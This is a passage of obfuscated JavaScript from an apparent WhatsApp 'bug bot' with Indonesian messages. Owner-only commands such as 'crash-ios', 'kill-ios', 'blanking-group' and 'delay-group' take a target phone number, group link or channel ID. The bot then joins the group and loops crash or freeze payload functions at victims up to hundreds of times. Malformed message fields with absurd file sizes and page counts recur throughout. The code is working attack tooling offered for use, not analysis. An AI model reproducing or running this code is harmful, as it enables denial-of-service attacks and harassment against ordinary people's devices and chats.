                  'deviceListMetadata': {},
                  'deviceListMetadataVersion': 0x2
                },
                'interactiveMessage': proto.Message.InteractiveMessage.fromObject({
                  'body': proto.Message.InteractiveMessage.Body.fromObject({
                    'text': "*DEVELOPER NIKA*"
                  }),
                  'contextInfo': {},
                  'carouselMessage': proto.Message.InteractiveMessage.CarouselMessage.fromObject({
                    'cards': [{
                      'header': proto.Message.InteractiveMessage.Header.fromObject({
                        'title': "*Depayy*",
                        'hasMediaAttachment': true,
                        ..._0x238bfc
                      }),
                      'nativeFlowMessage': proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({
                        'buttons': [{
                          'name': "cta_url",
                          'buttonParamsJson': "{\"display_text\":\"Whatsapp Depay\",\"url\":\"https://wa.me/628982103547\",\"merchant_url\":\"https://www.google.com\"}"
                        }, {
                          'name': "cta_url",
                          'buttonParamsJson': "{\"display_text\":\"Telegram\",\"url\":\"https://t.me/DepayOffc\",\"merchant_url\":\"https://www.google.com\"}"
                        }, {
                          'name': "cta_url",
                          'buttonParamsJson': "{\"display_text\":\"Saluran Nika\",\"url\":\"https://whatsapp.com/channel/0029Vb8yDHFAYlUJ2er9370V\",\"merchant_url\":\"https://www.google.com\"}"
                        }]
                      })
                    }]
                  })
                })
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
          await _0x5e8bb6.relayMessage(_0x160d38.chat, _0x50bdd7.message, {
            'messageId': _0x50bdd7.key.id
          });
        }
        break;
      case 'tqto':
        {
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '☀',
              'key': _0x160d38.key
            }
          });
          let _0x5b9ad0 = await prepareWAMessageMedia({
            'image': fs.readFileSync('./image/Nika1.jpg')
          }, {
            'upload': _0x5e8bb6.waUploadToServer
          });
          const _0x432de5 = await generateWAMessageFromContent(_0x160d38.chat, {
            'ephemeralMessage': {
              'message': {
                'messageContextInfo': {
                  'deviceListMetadata': {},
                  'deviceListMetadataVersion': 0x2
                },
                'interactiveMessage': proto.Message.InteractiveMessage.fromObject({
                  'body': proto.Message.InteractiveMessage.Body.fromObject({
                    'text': "*ThanksTo*"
                  }),
                  'contextInfo': {},
                  'carouselMessage': proto.Message.InteractiveMessage.CarouselMessage.fromObject({
                    'cards': [{
                      'header': proto.Message.InteractiveMessage.Header.fromObject({
                        'title': "`ThanksTo`\nDepay [ Creator ]\nRafly [ AbangDepay ]\nRiz [ Partner ]\nAsep [ BestFriend ]\nNted [ BestFriend ]\nCorza [ BestFriend ] \nRapli [ BestFriend ] \nRaflie [ BestFriend ]\nWiz [ Partner ]\nYudz [ Partner ]\nZan [ Partner ]\nkato [ Partner ]\nAll Partner \nAll pengguna script\n",
                        'hasMediaAttachment': true,
                        ..._0x5b9ad0
                      }),
                      'nativeFlowMessage': proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({
                        'buttons': [{
                          'name': "cta_url",
                          'buttonParamsJson': "{\"display_text\":\"Saluran Nika\",\"url\":\"https://whatsapp.com/channel/0029Vb8yDHFAYlUJ2er9370V\",\"merchant_url\":\"https://www.google.com\"}"
                        }]
                      })
                    }]
                  })
                })
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
          await _0x5e8bb6.relayMessage(_0x160d38.chat, _0x432de5.message, {
            'messageId': _0x432de5.key.id
          });
        }
        break;
      case "crash-saluran":
        {
          if (!_0x19b9ff) {
            return;
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Masukkan ID newsletter!\nContoh: .ch id@newsletter"
            }, {
              'quoted': _0x160d38
            });
          }
          let _0x3322c1 = _0x316a70.trim();
          await (async () => {
            for (let _0x31d850 = 0x0; _0x31d850 < 0x14; _0x31d850++) {
              await _0x3b1423(_0x3322c1);
              await _0x344707(_0x3322c1);
              await _0x1db18a(_0x3322c1);
            }
          })();
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': "✅ Berhasil mengirim Bug ke " + _0x3322c1 + '.'
          }, {
            'quoted': _0x160d38
          });
          break;
        }
      case 'bugch':
        {
          if (!_0x19b9ff) {
            return;
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Masukkan ID newsletter!\nContoh: .ch id@newsletter"
            }, {
              'quoted': _0x160d38
            });
          }
          let _0x3f7abb = _0x316a70.trim();
          await (async () => {
            for (let _0x5d86bf = 0x0; _0x5d86bf < 0x14; _0x5d86bf++) {
              await _0x1db18a(_0x3f7abb);
              await _0x3b1423(_0x3f7abb);
              await _0x344707(_0x3f7abb);
            }
          })();
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': "✅ Berhasil mengirim Bug ke " + _0x3f7abb + " "
          }, {
            'quoted': _0x160d38
          });
          break;
        }
      case 'delay-group':
        {
          if (!_0x473a8c && !_0x19b9ff && !_0x331546) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Khusus Owner",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "*Example:*\n" + (_0x22efe9 + _0x585090) + " https:// Atau 9741@g.us",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x4ac30f = _0x253028[0x0];
          let _0x2963be;
          if (_0x4ac30f.includes("https://chat.whatsapp.com/")) {
            _0x2963be = _0x4ac30f.split("https://chat.whatsapp.com/")[0x1];
            if (!_0x2963be) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "invalid group link",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            try {
              let _0x464410 = await _0x5e8bb6.groupAcceptInvite(_0x2963be);
              _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Sukses! " + _0x585090 + " Mengirimkan Virus Kedalam Grup: " + _0x4ac30f + " (Group ID: " + _0x2963be + ')',
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
              for (let _0x39d524 = 0x0; _0x39d524 < 0x12c; _0x39d524++) {
                await _0x108458(_0x464410);
                await _0x108458(_0x464410);
                await _0x108458(_0x464410);
                await _0x108458(_0x464410);
              }
            } catch (_0x4e87d9) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Bot Harus Keluar Dari Grup Yang Ingin DiSerang Terlebih Dahulu.",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
          } else {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Sukses! " + _0x585090 + " Mengirimkan Virus Kedalam Grup: " + _0x4ac30f,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
            for (let _0x305b7b = 0x0; _0x305b7b < 0x12c; _0x305b7b++) {
              await _0x108458(_0x4ac30f);
              await _0x4d9923(_0x4ac30f);
              await _0x108458(_0x4ac30f);
              await _0x4d9923(_0x4ac30f);
            }
          }
        }
        break;
      case 'blanking-group':
        {
          if (!_0x473a8c && !_0x19b9ff && !_0x331546) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Khusus Owner",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "*Example:*\n" + (_0x22efe9 + _0x585090) + " https:// Atau 9741@g.us",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x51b387 = _0x253028[0x0];
          let _0x154b63;
          if (_0x51b387.includes('https://chat.whatsapp.com/')) {
            _0x154b63 = _0x51b387.split('https://chat.whatsapp.com/')[0x1];
            if (!_0x154b63) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "invalid group link",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            try {
              let _0xc95cc6 = await _0x5e8bb6.groupAcceptInvite(_0x154b63);
              _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Sukses! " + _0x585090 + " Mengirimkan Virus Kedalam Grup: " + _0x51b387 + " (Group ID: " + _0x154b63 + ')',
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
              for (let _0x18b173 = 0x0; _0x18b173 < 0x12c; _0x18b173++) {
                await _0x39e6d4(_0xc95cc6);
                await _0x336912(_0xc95cc6);
                await _0x39e6d4(_0xc95cc6);
                await _0x336912(_0xc95cc6);
                await _0x39e6d4(_0xc95cc6);
                await _0x336912(_0xc95cc6);
                await _0x39e6d4(_0xc95cc6);
                await _0x336912(_0xc95cc6);
              }
            } catch (_0x3310a9) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Bot Harus Keluar Dari Grup Yang Ingin DiSerang Terlebih Dahulu.",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
          } else {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Sukses! " + _0x585090 + " Mengirimkan Virus Kedalam Grup: " + _0x51b387,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
            for (let _0x2f481f = 0x0; _0x2f481f < 0x12c; _0x2f481f++) {
              await _0x39e6d4(_0x51b387);
              await _0x336912(_0x51b387);
              await _0x39e6d4(_0x51b387);
              await _0x336912(_0x51b387);
              await _0x39e6d4(_0x51b387);
              await _0x336912(_0x51b387);
              await _0x39e6d4(_0x51b387);
              await _0x336912(_0x51b387);
            }
          }
        }
        break;
      case "combobug-group":
        {
          if (!_0x473a8c && !_0x19b9ff && !_0x331546) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Khusus Owner",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "*Example:*\n" + (_0x22efe9 + _0x585090) + " https:// Atau 9741@g.us",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0xf6af29 = _0x253028[0x0];
          let _0x459037;
          if (_0xf6af29.includes("https://chat.whatsapp.com/")) {
            _0x459037 = _0xf6af29.split("https://chat.whatsapp.com/")[0x1];
            if (!_0x459037) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "invalid group link",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            try {
              let _0x51cb2f = await _0x5e8bb6.groupAcceptInvite(_0x459037);
              _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Sukses! " + _0x585090 + " Mengirimkan Virus Kedalam Grup: " + _0xf6af29 + " (Group ID: " + _0x459037 + ')',
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
              for (let _0x47661c = 0x0; _0x47661c < 0x12c; _0x47661c++) {
                await _0x4d9923(_0x51cb2f);
                await _0x108458(_0x51cb2f);
                await _0x39e6d4(_0x51cb2f);
                await _0x4d9923(_0x51cb2f);
              }
            } catch (_0x27ded3) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Bot Harus Keluar Dari Grup Yang Ingin DiSerang Terlebih Dahulu.",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
          } else {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Sukses! " + _0x585090 + " Mengirimkan Virus Kedalam Grup: " + _0xf6af29,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
            for (let _0x464d3c = 0x0; _0x464d3c < 0x12c; _0x464d3c++) {
              await _0x4d9923(_0xf6af29);
              await _0x108458(_0xf6af29);
              await _0x336912(_0xf6af29);
              await _0x39e6d4(_0xf6af29);
              await _0x4d9923(_0xf6af29);
              await _0x108458(_0xf6af29);
              await _0x4d9923(_0xf6af29);
              await _0x39e6d4(_0xf6af29);
            }
          }
        }
        break;
      case "bugios1":
      case "bugios2":
      case "bugios3":
      case "crash-ios":
      case 'kill-ios':
        {
          if (!_0x473a8c && !_0x19b9ff && !_0x331546) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Khusus Owner",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!q) {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Penggunaan " + (_0x22efe9 + _0x585090) + " 628xxx",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            let _0x546285 = q.replace(/[^0-9]/g, '');
            if (_0x546285.startsWith('0')) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Nomor dimulai dengan angka 0. Gantilah dengan nomor yang berawalan kode negara\n\nExample : " + (_0x22efe9 + _0x585090) + " 628xxx",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            let _0xd1cb0b = _0x546285 + "@s.whatsapp.net";
            let _0x7a171d = "𝐒𝐮𝐤𝐬𝐞𝐬 𝐒𝐞𝐧𝐝 𝐁𝐮𝐠 𝐓𝐨 𝐓𝐚𝐫𝐠𝐞𝐭 " + _0x546285 + "\n";
            if (_0xd1cb0b === _0x341ad3) {
              reply("bro mencoba ngebug developer🐭");
            } else {
              await _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'react': {
                  'text': '☀',
                  'key': _0x160d38.key
                }
              });
              await _0x117921(0x9c4);
              try {
                {
                  _0x3bc6d1(_0xd1cb0b);
                  _0x3bc6d1(_0xd1cb0b);
                }
                await _0x3333a9(_0x546285, _0x585090, "Delay Hard");
                _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'react': {
                    'text': '✅',
                    'key': _0x160d38.key
                  }
                });
                _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'image': _0x65189a,
                  'caption': _0x7a171d,
                  'footer': "© D-NIKA V14 GEN 1",
                  'buttons': [{
                    'buttonId': '.owner',
                    'buttonText': {
                      'displayText': 'Developer'
                    }
                  }],
                  'viewOnce': true,
                  'headerType': 0x6
                }, {
                  'quoted': _0x1b4be7
                });
              } catch (_0x2ae24f) {
                console.erorr(_0x2ae24f);
              }
            }
          }
        }
        break;
      case "blank3":
      case "blank2":
      case "comboblank":
        {
          if (!_0x473a8c && !_0x19b9ff && !_0x331546) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Khusus Owner",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!q) {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Penggunaan " + (_0x22efe9 + _0x585090) + " 628xxx",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            let _0x371825 = q.replace(/[^0-9]/g, '');
            if (_0x371825.startsWith('0')) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Nomor dimulai dengan angka 0. Gantilah dengan nomor yang berawalan kode negara\n\nExample : " + (_0x22efe9 + _0x585090) + " 628xxx",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            let _0x494ff8 = _0x371825 + "@s.whatsapp.net";
            let _0x2a08f9 = "𝐒𝐮𝐤𝐬𝐞𝐬 𝐒𝐞𝐧𝐝 𝐁𝐮𝐠 𝐓𝐨 𝐓𝐚𝐫𝐠𝐞𝐭 " + _0x371825 + "\n";
            if (_0x494ff8 === _0x341ad3) {
              reply("bro mencoba ngebug developer🐭");
            } else {
              await _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'react': {
                  'text': '☀',
                  'key': _0x160d38.key
                }
              });
              await _0x117921(0x9c4);
              try {
                {
                  _0x35532b(_0x494ff8);
                  _0x1be872(_0x494ff8);
                  _0x35532b(_0x494ff8);
                }
                await _0x3333a9(_0x371825, _0x585090, "Delay Hard");
                _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'react': {
                    'text': '✅',
                    'key': _0x160d38.key
                  }
                });
                _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'image': _0x65189a,
                  'caption': _0x2a08f9,
                  'footer': "© D-NIKA V14 GEN 1",
                  'buttons': [{
                    'buttonId': ".owner",
                    'buttonText': {
                      'displayText': "Developer"
                    }
                  }],
                  'viewOnce': true,
                  'headerType': 0x6
                }, {
                  'quoted': _0x1b4be7
                });
              } catch (_0xdeec4e) {
                console.erorr(_0xdeec4e);
              }
            }
          }
        }
        break;
      case 'blank1':
      case 'blanking':
        {
          if (!_0x473a8c && !_0x19b9ff && !_0x331546) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Khusus Owner",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!q) {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Penggunaan " + (_0x22efe9 + _0x585090) + " 628xxx",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            let _0x1148d3 = q.replace(/[^0-9]/g, '');
            if (_0x1148d3.startsWith('0')) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Nomor dimulai dengan angka 0. Gantilah dengan nomor yang berawalan kode negara\n\nExample : " + (_0x22efe9 + _0x585090) + " 628xxx",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
